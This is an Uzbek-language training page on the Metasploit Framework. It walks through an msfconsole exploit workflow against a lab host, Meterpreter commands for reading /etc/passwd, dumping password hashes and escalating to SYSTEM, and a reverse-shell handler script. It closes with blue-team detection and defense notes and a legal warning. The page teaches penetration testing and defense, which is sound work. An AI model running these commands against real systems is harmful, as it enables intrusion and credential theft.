# Senior · Metasploit Framework

> **Qisqacha:** Metasploit (MSF) — dunyodagi eng mashhur exploitation freymvorki. Modullar (exploit/auxiliary/payload/post/encoder), msfconsole workflow, Meterpreter sessiya, post-exploitation. Bu yerda to‘liq workflow + blue team tomondan aniqlash. Faqat o‘z lab’ingiz (Metasploitable) yoki ruxsatli nishonda.
>
> To‘liq tafsilot pastda. Qonuniy eslatma tagida.

---

## 1. Metasploit nima
Exploit, payload, post-exploitation va yordamchi modullarning yagona freymvorki. Zaiflikni topishdan to nazoratni olishgacha.

```bash
msfconsole                         # asosiy konsol
msfconsole -q                      # bannersiz
```

## 2. Modul turlari
| Tur | Vazifasi |
|---|---|
| **exploit** | Zaiflikdan foydalanish |
| **payload** | Muvaffaqiyatdan keyin bajariladigan kod (shell, meterpreter) |
| **auxiliary** | Skaner, fuzzer, brute (exploit emas) |
| **post** | Post-exploitation (ma'lumot yig‘ish) |
| **encoder** | Payload’ni kodlash |
| **nops** | NOP sled |

### Payload turlari
- **Staged** (`windows/meterpreter/reverse_tcp`) — kichik "stager" + keyin asosiy qism yuklanadi.
- **Stageless** (`windows/meterpreter_reverse_tcp`) — hammasi birdan.
- **Bind** — target port ochadi; **Reverse** — target attacker’ga ulanadi.

## 3. Asosiy workflow
```bash
msfconsole -q
search type:exploit name:vsftpd       # modul qidirish
use exploit/unix/ftp/vsftpd_234_backdoor
info                                   # modul haqida
show options                           # kerakli sozlamalar
set RHOSTS 192.168.56.20               # nishon
set LHOST 192.168.56.10                # o‘zingiz (reverse uchun)
show payloads                          # mos payloadlar
set PAYLOAD ...
check                                  # zaifmi (ba'zi modullarda)
run                                    # yoki exploit
```

## 4. Muhim buyruqlar
```bash
search cve:2021 platform:windows
sessions -l                            # faol sessiyalar
sessions -i 1                          # sessiyaga kirish
background                             # sessiyani fonga (Ctrl+Z)
jobs                                   # fon vazifalari
setg RHOSTS ...                        # global o‘zgaruvchi
```

## 5. Auxiliary modullar (skan/enum)
```bash
use auxiliary/scanner/portscan/tcp
use auxiliary/scanner/smb/smb_version
use auxiliary/scanner/ssh/ssh_login    # faqat o‘z lab test akkaunt
```

## 6. Meterpreter (kuchli payload)
Target’da ishlaydigan ilg‘or sessiya — xotirada, diskka yozmaydi.
```bash
# Sessiya ichida:
sysinfo                                # tizim ma'lumoti
getuid                                 # kim bo‘lib ishlayapmiz
getprivs                               # imtiyozlar
ps                                     # jarayonlar
shell                                  # oddiy shell’ga o‘tish
download /etc/passwd                   # fayl olish
upload tool.sh /tmp/                    # fayl yuklash
hashdump                               # parol hashlari (Windows)
screenshot                             # ekran
getsystem                              # SYSTEM’ga ko‘tarilish (Windows)
migrate <pid>                          # boshqa jarayonga o‘tish
```

## 7. Post-exploitation modullari
```bash
run post/multi/recon/local_exploit_suggester   # privesc tavsiya
run post/windows/gather/enum_logged_on_users
run post/linux/gather/enum_configs
```

## 8. Resource skriptlar (avtomatlashtirish)
```bash
# auto.rc
use exploit/multi/handler
set PAYLOAD linux/x64/meterpreter/reverse_tcp
set LHOST 192.168.56.10
set LPORT 4444
run
```
```bash
msfconsole -r auto.rc
```

## 9. msfdb (ma'lumotlar bazasi)
```bash
msfdb init
db_status
db_nmap -sV 192.168.56.20              # nmap natijasini MSF’ga
hosts; services; vulns                  # yig‘ilgan ma'lumot
```

## 10. 🛡️ BLUE TEAM — Metasploit’ni aniqlash

Metasploit **shovqinli** — ko‘p iz qoldiradi:
- **Meterpreter traffic**: xarakterli TLS naqsh, muntazam "keep-alive" paketlar. Suricata/Zeek signaturalari bor.
- **Default sozlamalar**: port 4444, default sertifikat — IDS ushlaydi.
- **Jarayon anomaliyasi**: `migrate` qilgan jarayon, xotira in'ektsiyasi — EDR ko‘radi.
- **Exploit urinishlari**: muvaffaqiyatsiz exploit server log/crash qoldiradi.

```
# Detection:
# - Suricata: ET MALWARE Meterpreter qoidalari
# - Sysmon Event 8 (CreateRemoteThread), 10 (ProcessAccess) — in'ektsiya
# - Nonstandart outbound (4444, 443 to‘satdan)
```

### Himoya
- EDR (meterpreter in-memory’ni ushlaydi)
- Egress filtering, IDS/IPS
- Patch (ko‘p MSF exploit eski CVE’lar)
- Application allowlisting
- Network segmentatsiya (lateral movement’ni cheklash)

## 11. Amaliy (faqat Metasploitable)
1. Metasploitable 2’ni `db_nmap` bilan skanerlang.
2. vsftpd yoki samba zaifligidan shell oling.
3. Meterpreter bilan ma'lumot yig‘ing, `local_exploit_suggester` ishlating.
4. **Blue team:** Suricata o‘rnatib, meterpreter traffic alertini ko‘ring.

---

---

## ⚖️ Qonuniy eslatma

Bu sahifadagi tool va texnikalar **faqat o‘zingizga tegishli yoki egasidan yozma ruxsat (Rules of Engagement) olingan** tizimlarda qo‘llanadi. Ruxsatsiz skanerlash, parol sinash, kirish yoki ma’lumot o‘g‘irlash — O‘zbekiston Jinoyat Kodeksi (272–278-moddalar) va xalqaro qonunlar bo‘yicha **jinoiy javobgarlik**. Professional pentest doim **scope hujjati + yozma ruxsat** bilan boshlanadi. Mashq uchun: o‘z VM laboratoriyangiz, TryHackMe, Hack The Box, VulnHub.
